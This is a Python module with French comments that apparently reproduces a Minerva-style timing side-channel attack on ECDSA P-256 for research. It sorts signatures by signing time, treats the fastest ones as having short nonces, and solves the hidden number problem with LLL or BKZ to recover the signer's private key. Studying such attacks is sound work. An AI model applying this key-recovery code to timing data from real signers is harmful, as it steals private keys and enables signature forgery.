"""Attaque temporelle facon Minerva.

L'attaquant ne voit que des triplets (message, signature, duree). Le double-and-add de la
victime fait k.bit_length()-1 iterations : une signature rapide a probablement un nonce
court, c'est-a-dire des bits de poids fort nuls. On trie donc par duree, on garde les plus
rapides, et on resout le HNP avec le modele "B bits de poids fort nuls" en tolerant
quelques fausses selections (tirages de sous-ensembles).

Format d'un lot (JSON Lines) :
    {"type": "header", "curve": "P-256", "hash": "SHA-256", "Qx": "...", "Qy": "..."}
    {"msg": "<hex>", "r": "<hex>", "s": "<hex>", "t_ns": 1234567}
    ...
"""
import json
import random
import time

from victim.ecdsa import Signature
from attack.hnp import to_hnp, attack

# Nombre de signatures utilise pour chaque biais suppose, et algorithme associe.
# Valeurs tirees des mesures du tableau 1 (seuil a 100 % + une petite marge).
DEFAULT_SCHEDULE = [
    # (B, m, algo, taille du vivier, essais)
    (8, 40, "lll", 52, 40),
    (7, 46, "lll", 60, 40),
    (6, 56, "lll", 72, 40),
    (5, 75, "lll", 95, 40),
    (4, 100, "bkz30", 120, 3),
]


def load_lot(path):
    Q, sigs = None, []
    with open(path) as f:
        for line in f:
            o = json.loads(line)
            if o.get("type") == "header":
                Q = (int(o["Qx"], 16), int(o["Qy"], 16))
                continue
            sigs.append(Signature(bytes.fromhex(o["msg"]), int(o["r"], 16), int(o["s"], 16),
                                  duration_ns=int(o["t_ns"])))
    return Q, sigs


def save_lot(path, Q, sigs):
    with open(path, "w") as f:
        f.write(json.dumps({"type": "header", "curve": "P-256", "hash": "SHA-256",
                            "Qx": "%064x" % Q[0], "Qy": "%064x" % Q[1]}) + "\n")
        for s in sigs:
            f.write(json.dumps({"msg": s.msg.hex(), "r": "%064x" % s.r, "s": "%064x" % s.s,
                                "t_ns": int(s.duration_ns)}) + "\n")


def timing_attack(Q, sigs, schedule=DEFAULT_SCHEDULE, seed=0, log=print, max_tours=8):
    """Renvoie (d, infos) ; d vaut None en cas d'echec."""
    rng = random.Random(seed)
    order = sorted(sigs, key=lambda s: s.duration_ns)
    t0 = time.time()
    tried = 0
    for B, m, algo, pool, trials in schedule:
        if pool > len(order):
            continue
        cand = to_hnp(order[:pool], "msb_zero", B)
        log(f"[B={B}] {pool} signatures les plus rapides retenues, sous-ensembles de m={m}, {algo.upper()}")
        for trial in range(trials):
            subset = cand[:m] if trial == 0 else rng.sample(cand, m)
            res = attack(subset, B, Q, algo, max_tours=max_tours)
            tried += 1
            if res.d is not None:
                info = dict(B=B, m=m, algo=algo, pool=pool, trial=trial + 1, attempts=tried,
                            seconds=time.time() - t0, collected=len(sigs))
                log(f"[B={B}] essai {trial + 1:3d} : cle trouvee ({res.seconds:.2f} s pour ce reseau)")
                return res.d, info
            if trial < 3 or (trial + 1) % 10 == 0:
                log(f"[B={B}] essai {trial + 1:3d} : echec (reseau de dimension {res.dim}, {res.seconds:.2f} s)")
    return None, dict(attempts=tried, seconds=time.time() - t0, collected=len(sigs))


def purity(sigs_with_k, top, B):
    """Part des `top` signatures les plus rapides dont le nonce a vraiment B bits nuls
    (verite terrain : uniquement pour les mesures, jamais pour l'attaque)."""
    order = sorted(sigs_with_k, key=lambda s: s.duration_ns)[:top]
    return sum(1 for s in order if s.k.bit_length() <= 256 - B) / top
